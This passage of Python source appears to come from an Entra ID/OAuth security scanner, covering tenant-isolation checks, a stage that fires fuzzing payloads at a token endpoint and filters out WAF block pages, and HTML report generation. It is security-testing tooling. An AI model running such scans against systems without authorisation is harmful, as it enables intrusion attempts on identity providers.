                                f"Token issuer ({issuer}) does not contain the tenant ID "
                                f"({tenant_ctx.tenant_id}). This could indicate a cross-tenant "
                                "token or misconfigured issuer validation."
                            ),
                            "recommendation": "Validate that token issuer matches the expected tenant",
                        })
                        tests_run += 1

                # Check for v1.0 vs v2.0 token version
                token_ver = raw.get('ver', '')
                if token_ver == '1.0':
                    findings.append({
                        "type": "legacy_token_version",
                        "severity": "low",
                        "message": "Token uses v1.0 format. v2.0 tokens have better security defaults.",
                        "recommendation": "Migrate to v2.0 token format via app registration manifest",
                    })
            except Exception as e:
                logger.debug(f"Extended IDOR checks failed: {e}")

            progress.update_stage(ScanStage.IDOR_TESTING, 0.7, "Checking multi-tenant indicators...")

            # Note about full IDOR testing
            findings.append({
                "type": "idor_limited_scope",
                "severity": "info",
                "message": (
                    "Full cross-tenant IDOR testing requires 2+ tenant credentials. "
                    "Current scan performed single-tenant posture analysis only. "
                    "Use 'idor' subcommand with multiple tenant configs for comprehensive testing."
                ),
            })

            progress.update_stage(
                ScanStage.IDOR_TESTING, 0.9,
                f"Found {len(findings)} findings ({tests_run} tests)"
            )

            result = {
                "findings": findings,
                "tests_run": tests_run,
                "full_idor_available": False,
                "note": "Full IDORTester requires 2+ tenant credentials",
            }

            # Save results
            session.save_stage_result(ScanStage.IDOR_TESTING, result)

            # Update finding counts
            for finding in findings:
                sev = finding.get("severity", "info").lower()
                if sev == "critical":
                    session.metadata.critical_findings += 1
                elif sev == "high":
                    session.metadata.high_findings += 1
                elif sev == "medium":
                    session.metadata.medium_findings += 1
                elif sev == "low":
                    session.metadata.low_findings += 1

            session.metadata.total_findings += len(findings)
            session.save_metadata()

            return result

        except Exception as e:
            logger.error(f"IDOR testing stage failed: {e}")
            session.save_stage_result(ScanStage.IDOR_TESTING, {"error": str(e)})
            return {"error": str(e)}
    
    async def _stage_fuzzing(
        self,
        url: str,
        token: Optional[AuthToken],
        metadata: Optional[ProviderMetadata],
        session: ScanSession,
        progress: ProgressTracker
    ) -> Dict[str, Any]:
        """Execute fuzzing stage using FuzzingExecutor and PayloadGenerator."""
        try:
            from .fuzzing.payloads import (
                TokenManipulationPayloads,
                EndpointFuzzingPayloads,
                BusinessLogicPayloads,
                generate_all_payloads,
            )
            from .fuzzing.executor import FuzzingExecutor, ExecutionConfig

            progress.update_stage(ScanStage.FUZZING, 0.1, "Generating payloads...")

            # Determine target URL for fuzzing
            fuzz_target = url
            if metadata and metadata.token_endpoint:
                fuzz_target = metadata.token_endpoint

            # Generate payloads (token manipulation needs the access token)
            original_token = token.access_token if token else None
            payloads = generate_all_payloads(
                target_url=fuzz_target,
                original_token=original_token,
            )

            logger.info(f"Generated {len(payloads)} fuzzing payloads")
            progress.update_stage(
                ScanStage.FUZZING, 0.2,
                f"Generated {len(payloads)} payloads, executing..."
            )

            # Configure executor
            config = ExecutionConfig(
                timeout=int(self.http_client.timeout),
                rate_limit=10,
                parallel_requests=5,
                verify_ssl=self.http_client.verify_ssl,
                capture_responses=True,
                verbose=False,
            )

            executor = FuzzingExecutor(config, http_client=self.http_client._client)

            # Progress callback
            def on_progress(current: int, total: int):
                pct = 0.2 + (current / total) * 0.7 if total > 0 else 0.5
                progress.update_stage(
                    ScanStage.FUZZING, pct,
                    f"Testing payload {current}/{total}..."
                )

            # Execute all payloads
            exec_results = await executor.execute_all(
                payloads=payloads,
                target_url=fuzz_target,
                progress_callback=on_progress,
            )

            # ── Baseline request: fetch the target WITHOUT any attack payload ──
            # We compare fuzz responses against this to detect WAF/generic pages
            baseline_body = ""
            baseline_status = None
            try:
                import httpx as _httpx
                if self.http_client._client:
                    _bl = await self.http_client._client.get(fuzz_target)
                    baseline_body = _bl.text[:2000] if _bl.text else ""
                    baseline_status = _bl.status_code
            except Exception:
                pass

            # ── WAF / block-page signatures ──
            WAF_SIGNATURES = [
                # Radware CloudWAF
                "unauthorized activity detected",
                "cloudwebsec@radware.com",
                # Cloudflare
                "attention required! | cloudflare",
                "cf-chl-bypass",
                "checking your browser before accessing",
                "cf-ray",
                "performance & security by cloudflare",
                # Akamai
                "access denied | akamai",
                "reference&#32;&#35;",
                # AWS WAF
                "request blocked",
                "aws waf",
                # Azure Front Door / App Gateway
                "this request has been blocked",
                "azure front door",
                # Imperva / Incapsula
                "incapsula incident id",
                "powered by incapsula",
                # F5 BIG-IP ASM
                "the requested url was rejected",
                "support id:",
                # Barracuda
                "barracuda web application firewall",
                # Generic block pages
                "web application firewall",
                "request denied",
                "forbidden by security policy",
            ]

            def _is_waf_page(body: str) -> bool:
                """Check if response body matches known WAF block pages."""
                if not body:
                    return False
                lower = body.lower()
                return any(sig in lower for sig in WAF_SIGNATURES)

            def _is_generic_page(body: str) -> bool:
                """Check if response matches a generic/default page (login, error, etc.)."""
                if not body or not baseline_body:
                    return False
                # Simple similarity: if ≥80% of the baseline appears, it's the same page
                # Use a fast check: compare first 500 chars stripped of whitespace
                def _norm(s):
                    return "".join(s.lower().split())[:500]
                b = _norm(baseline_body)
                r = _norm(body)
                if not b:
                    return False
                # Count matching chars
                match_len = 0
                for i, ch in enumerate(r[:len(b)]):
                    if i < len(b) and ch == b[i]:
                        match_len += 1
                similarity = match_len / len(b) if b else 0
                return similarity > 0.80

            # IdP login page signatures — these are NOT vulnerability indicators
            IDP_LOGIN_SIGNATURES = [
                # Microsoft Entra
                "sign in to your account",
                "<!-- copyright (c) microsoft corporation. all rights reserved. -->",
                "microsoftonline.com",
                "aadcdn.msftauth.net",
                "aadcdn.msauth.net",
                # Okta
                "okta-signin-widget",
                "oktacdn.com",
                ".okta.com",
            ]

            def _is_idp_login_page(body: str) -> bool:
                """Check if response is a standard IdP login page (MS Entra or Okta)."""
                if not body:
                    return False
                lower = body.lower()
                return sum(1 for sig in IDP_LOGIN_SIGNATURES if sig in lower) >= 2

            def _response_indicates_processing(er) -> bool:
                """Check if the response shows the server actually processed the payload."""
                body = (er.response_body or "").lower()

                # IdP login pages (Microsoft/Okta) are never a vulnerability indicator
                if _is_idp_login_page(body):
                    return False

                # Signs the payload was processed (not just a generic page):
                indicators = [
                    "invalid_grant",        # OAuth error = server parsed the request
                    "invalid_client",       # OAuth error
                    "invalid_request",      # OAuth error
                    "unsupported_grant",    # OAuth error
                    "aadsts",              # Entra ID error code = server processed it
                    "e000",                # Okta error code prefix (E0000xxx)
                    "error_description",    # OAuth error response
                    '"error":',            # JSON error body (strict: needs colon after)
                    "access_token",        # Token in response = very interesting
                    "id_token",            # Token in response
                    "refresh_token",       # Token in response
                ]
                return any(ind in body for ind in indicators)

            # ── Analyze results with smart filtering ──
            findings = []
            waf_detected = False
            waf_blocked_count = 0

            for er in exec_results:
                body = er.response_body or ""

                # Check for WAF block pages
                if _is_waf_page(body):
                    waf_blocked_count += 1
                    waf_detected = True
                    continue  # WAF blocked it → not a finding

                # Skip if response is the same generic page as baseline
                if _is_generic_page(body):
                    continue

                # Only flag responses that show the server actually processed the payload
                if er.status_code and er.status_code in [200, 201, 302, 303]:
                    processed = _response_indicates_processing(er)

                    if er.category == "Token Manipulation" and er.severity in ["critical", "high"]:
                        if processed:
                            findings.append({
                                "type": f"fuzz_{er.name.lower().replace(' ', '_')}",
                                "severity": er.severity,
                                "message": f"Attack vector '{er.name}' returned HTTP {er.status_code} with server processing indicators",
                                "vector_id": er.vector_id,
                                "category": er.category,
                                "status_code": er.status_code,
                                "response_time": er.response_time,
                            })
                    elif er.category == "Endpoint Fuzzing":
                        if processed or er.status_code in [201]:
                            findings.append({
                                "type": f"fuzz_{er.name.lower().replace(' ', '_')}",
                                "severity": er.severity,
                                "message": f"Endpoint fuzzing '{er.name}' returned HTTP {er.status_code} with server processing indicators",
                                "vector_id": er.vector_id,
                                "category": er.category,
                                "status_code": er.status_code,
                            })
                    elif er.category == "Business Logic":
                        if processed:
                            findings.append({
                                "type": f"fuzz_{er.name.lower().replace(' ', '_')}",
                                "severity": er.severity,
                                "message": f"Business logic test '{er.name}' returned HTTP {er.status_code} with server processing indicators",
                                "vector_id": er.vector_id,
                                "category": er.category,
                                "status_code": er.status_code,
                            })

            # Add WAF detection as informational finding
            if waf_detected:
                findings.append({
                    "type": "waf_detected",
                    "severity": "info",
                    "message": f"WAF/security gateway detected — blocked {waf_blocked_count}/{len(exec_results)} fuzz payloads",
                    "category": "Infrastructure",
                    "status_code": None,
                })

            summary = executor.get_summary()

            # Add WAF info to summary
            if waf_detected:
                summary["waf_detected"] = True
                summary["waf_blocked"] = waf_blocked_count
                logger.info(f"WAF detected: blocked {waf_blocked_count}/{len(exec_results)} payloads")

            real_findings = [f for f in findings if f.get("severity") != "info"]
            progress.update_stage(
                ScanStage.FUZZING, 0.95,
                f"Tested {len(exec_results)} payloads, {len(real_findings)} real findings"
                + (f", WAF blocked {waf_blocked_count}" if waf_detected else "")
            )

            result = {
                "findings": findings,
                "payloads_tested": len(exec_results),
                "summary": summary,
                "execution_results": [er.to_dict() for er in exec_results[:50]],  # Cap detail for report size
            }

            # Save results
            session.save_stage_result(ScanStage.FUZZING, result)

            # Update finding counts
            for finding in findings:
                sev = finding.get("severity", "info").lower()
                if sev == "critical":
                    session.metadata.critical_findings += 1
                elif sev == "high":
                    session.metadata.high_findings += 1
                elif sev == "medium":
                    session.metadata.medium_findings += 1
                elif sev == "low":
                    session.metadata.low_findings += 1

            session.metadata.total_findings += len(findings)
            session.save_metadata()

            return result

        except Exception as e:
            logger.error(f"Fuzzing stage failed: {e}")
            session.save_stage_result(ScanStage.FUZZING, {"error": str(e)})
            return {"error": str(e)}
    
    async def _stage_report_generation(
        self,
        session: ScanSession,
        progress: ProgressTracker
    ) -> None:
        """Execute report generation stage."""
        try:
            progress.update_stage(ScanStage.REPORT, 0.3, "Aggregating results...")
            
            # Load all stage results
            discovery = session.load_stage_result(ScanStage.DISCOVERY)
            authentication = session.load_stage_result(ScanStage.AUTHENTICATION)
            token_analysis = session.load_stage_result(ScanStage.TOKEN_ANALYSIS)
            oauth_flow = session.load_stage_result(ScanStage.OAUTH_FLOW)
            idor_testing = session.load_stage_result(ScanStage.IDOR_TESTING)
            fuzzing = session.load_stage_result(ScanStage.FUZZING)
            
            progress.update_stage(ScanStage.REPORT, 0.6, "Generating HTML report...")
            
            # Generate HTML report
            html = self._generate_html_report(
                session, discovery, authentication, token_analysis,
                oauth_flow, idor_testing, fuzzing
            )
            
            # Save report
            report_file = session.get_report_file()
            with open(report_file, "w") as f:
                f.write(html)
            
            progress.update_stage(ScanStage.REPORT, 0.9, f"Report saved: {report_file.name}")
            
            # Save to stage result
            session.save_stage_result(ScanStage.REPORT, {
                "report_file": str(report_file),
                "generated_at": datetime.utcnow().isoformat(),
            })
            
        except Exception as e:
            logger.error(f"Report generation stage failed: {e}")
            session.save_stage_result(ScanStage.REPORT, {"error": str(e)})
    
    def _generate_html_report(
        self,
        session: ScanSession,
        discovery: Dict,
        authentication: Dict,
        token_analysis: Dict,
        oauth_flow: Dict,
        idor_testing: Dict,
        fuzzing: Dict
    ) -> str:
        """Generate HTML report with remediation guidance."""
        # Aggregate all findings by stage
        staged_findings = {
            "Client-Side Security": [],
            "Token Analysis": [],
            "OAuth Flow": [],
            "IDOR / Tenant Isolation": [],
            "Fuzzing": [],
        }
        all_findings = []

        # Include client-side findings from discovery
        if discovery and "client_side_findings" in discovery:
            for f in discovery["client_side_findings"]:
                f["_stage"] = "Client-Side Security"
                staged_findings["Client-Side Security"].append(f)
                all_findings.append(f)

        for stage_name, result in [
            ("Token Analysis", token_analysis),
            ("OAuth Flow", oauth_flow),
            ("IDOR / Tenant Isolation", idor_testing),
            ("Fuzzing", fuzzing),
        ]:
            if result and "findings" in result:
                for f in result["findings"]:
                    f["_stage"] = stage_name
                    staged_findings[stage_name].append(f)
                    all_findings.append(f)

        # Sort findings by severity
        severity_order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
        all_findings.sort(key=lambda f: severity_order.get(f.get("severity", "info"), 5))

        # Severity badge colors
        sev_colors = {
            "critical": "#dc3545",
            "high": "#fd7e14",
            "medium": "#ffc107",
            "low": "#17a2b8",
            "info": "#6c757d",
        }

        # Generate finding HTML
        findings_html = ""
        if all_findings:
            for finding in all_findings:
                severity = finding.get("severity", "info")
                sev_color = sev_colors.get(severity, "#6c757d")
                rec = finding.get("recommendation", "")
                rec_html = f'<p class="remediation"><strong>Remediation:</strong> {rec}</p>' if rec else ""
                evidence = finding.get("evidence", "")
                ev_html = f'<p class="evidence"><strong>Evidence:</strong> <code>{evidence}</code></p>' if evidence else ""

                findings_html += f"""
        <div class="finding {severity}">
            <span class="severity-badge" style="background:{sev_color}">{severity.upper()}</span>
            <span class="stage-badge">{finding.get("_stage", "")}</span>
            <h4>{finding.get("type", "Unknown").replace("_", " ").title()}</h4>
            <p>{finding.get("message", "No description")}</p>
            {rec_html}
            {ev_html}
        </div>
"""
        else:
            findings_html = "        <p>No findings detected.</p>\n"

        # Executive summary
        total = session.metadata.total_findings
        crit = session.metadata.critical_findings
        high = session.metadata.high_findings
        risk_level = "CRITICAL" if crit > 0 else "HIGH" if high > 0 else "MEDIUM" if session.metadata.medium_findings > 0 else "LOW"
        risk_color = sev_colors.get(risk_level.lower(), "#17a2b8")

        # Stage summary
        fuzz_count = fuzzing.get("payloads_tested", 0) if fuzzing else 0

        html = f"""<!DOCTYPE html>
<html>
<head>
    <title>Security Scan Report - {session.url}</title>
    <style>
        * {{ box-sizing: border-box; }}
        body {{ font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; margin: 0; padding: 40px; background: #f0f2f5; color: #333; }}
        .container {{ max-width: 1200px; margin: 0 auto; }}
        .header {{ background: linear-gradient(135deg, #1a1a2e, #16213e); color: white; padding: 30px; border-radius: 12px; margin-bottom: 24px; }}
        .header h1 {{ margin: 0 0 10px 0; font-size: 28px; }}
        .header .meta {{ opacity: 0.85; font-size: 14px; line-height: 1.8; }}
        .card {{ background: white; border-radius: 12px; padding: 24px; margin-bottom: 24px; box-shadow: 0 2px 8px rgba(0,0,0,0.08); }}
        h2 {{ color: #1a1a2e; margin-top: 0; padding-bottom: 12px; border-bottom: 2px solid #f0f2f5; }}
        .risk-banner {{ text-align: center; padding: 20px; border-radius: 8px; color: white; font-size: 20px; font-weight: bold; margin-bottom: 16px; background: {risk_color}; }}
        .summary-grid {{ display: grid; grid-template-columns: repeat(5, 1fr); gap: 16px; margin: 16px 0; }}
        .summary-card {{ padding: 20px; text-align: center; border-radius: 8px; background: #f8f9fa; }}
        .summary-card .number {{ font-size: 32px; font-weight: bold; }}
        .summary-card .label {{ color: #666; margin-top: 8px; font-size: 13px; }}
        .summary-card.critical .number {{ color: #dc3545; }}
        .summary-card.high .number {{ color: #fd7e14; }}
        .summary-card.medium .number {{ color: #ffc107; }}
        .summary-card.low .number {{ color: #17a2b8; }}
        .summary-card.total .number {{ color: #007bff; }}
        .finding {{ padding: 16px 20px; margin: 12px 0; border-left: 4px solid #ffc107; background: #fefefe; border-radius: 0 8px 8px 0; box-shadow: 0 1px 3px rgba(0,0,0,0.06); }}
        .finding.critical {{ border-left-color: #dc3545; background: #fff5f5; }}
        .finding.high {{ border-left-color: #fd7e14; background: #fff8f0; }}
        .finding.medium {{ border-left-color: #ffc107; background: #fffdf0; }}
        .finding.low {{ border-left-color: #17a2b8; background: #f0fafe; }}
        .finding.info {{ border-left-color: #6c757d; background: #f8f9fa; }}
        .finding h4 {{ margin: 4px 0 8px 0; color: #1a1a2e; }}
        .severity-badge {{ display: inline-block; padding: 2px 10px; border-radius: 12px; color: white; font-size: 11px; font-weight: bold; text-transform: uppercase; margin-right: 8px; }}
        .stage-badge {{ display: inline-block; padding: 2px 10px; border-radius: 12px; background: #e9ecef; color: #495057; font-size: 11px; }}
        .remediation {{ background: #e8f5e9; padding: 10px 14px; border-radius: 6px; margin-top: 10px; font-size: 13px; color: #2e7d32; }}
        .evidence {{ font-size: 12px; color: #666; margin-top: 6px; }}
        pre {{ background: #f8f9fa; padding: 16px; border-radius: 8px; overflow-x: auto; font-size: 12px; border: 1px solid #e9ecef; }}
        .stage-stats {{ display: grid; grid-template-columns: repeat(4, 1fr); gap: 12px; margin-top: 12px; }}
        .stage-stat {{ padding: 12px; background: #f8f9fa; border-radius: 6px; text-align: center; }}
        .footer {{ text-align: center; color: #999; font-size: 12px; margin-top: 24px; padding: 16px; }}
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>Entra ID Security Scan Report</h1>
            <div class="meta">
                <strong>Target:</strong> {session.url}<br>
                <strong>Scan ID:</strong> {session.scan_id}<br>
                <strong>Date:</strong> {session.metadata.start_time.strftime('%Y-%m-%d %H:%M:%S UTC')}<br>
                <strong>Provider:</strong> {session.metadata.provider or 'Unknown'} |
                <strong>Auth Method:</strong> {session.metadata.auth_method or 'N/A'}
            </div>
        </div>

        <div class="card">
            <div class="risk-banner">Overall Risk: {risk_level}</div>
            <h2>Summary</h2>
            <div class="summary-grid">
                <div class="summary-card critical"><div class="number">{crit}</div><div class="label">Critical</div></div>
                <div class="summary-card high"><div class="number">{high}</div><div class="label">High</div></div>
                <div class="summary-card medium"><div class="number">{session.metadata.medium_findings}</div><div class="label">Medium</div></div>
                <div class="summary-card low"><div class="number">{session.metadata.low_findings}</div><div class="label">Low</div></div>
                <div class="summary-card total"><div class="number">{total}</div><div class="label">Total</div></div>
            </div>
            <div class="stage-stats">
                <div class="stage-stat"><strong>{len(staged_findings['Client-Side Security'])}</strong><br>Client-Side Findings</div>
                <div class="stage-stat"><strong>{len(staged_findings['Token Analysis'])}</strong><br>Token Findings</div>
                <div class="stage-stat"><strong>{len(staged_findings['OAuth Flow'])}</strong><br>OAuth Findings</div>
                <div class="stage-stat"><strong>{fuzz_count}</strong><br>Payloads Tested</div>
            </div>
        </div>

        <div class="card">
            <h2>Findings ({total})</h2>
{findings_html}
        </div>

        <div class="card">
            <h2>Scan Details</h2>

            <h3>Discovery</h3>
            <pre>{json.dumps(discovery, indent=2, default=str) if discovery else "No data"}</pre>

            <h3>Authentication</h3>
            <pre>{json.dumps({k: v for k, v in (authentication or {}).items() if k != "access_token"}, indent=2, default=str) if authentication else "No data"}</pre>

            <h3>Token Analysis</h3>
            <pre>{json.dumps({k: v for k, v in (token_analysis or {}).items() if k not in ["access_token", "id_token"]}, indent=2, default=str) if token_analysis else "No data"}</pre>
        </div>

        <div class="footer">
            Generated by Entra ID Security Tester | {session.metadata.start_time.strftime('%Y-%m-%d')}
        </div>
    </div>
</body>
</html>
"""

        return html
    
    async def close(self):
        """Close all resources."""
        await self.http_client.close()
        await self.provider_detector.close()
        await self.authenticator.close()
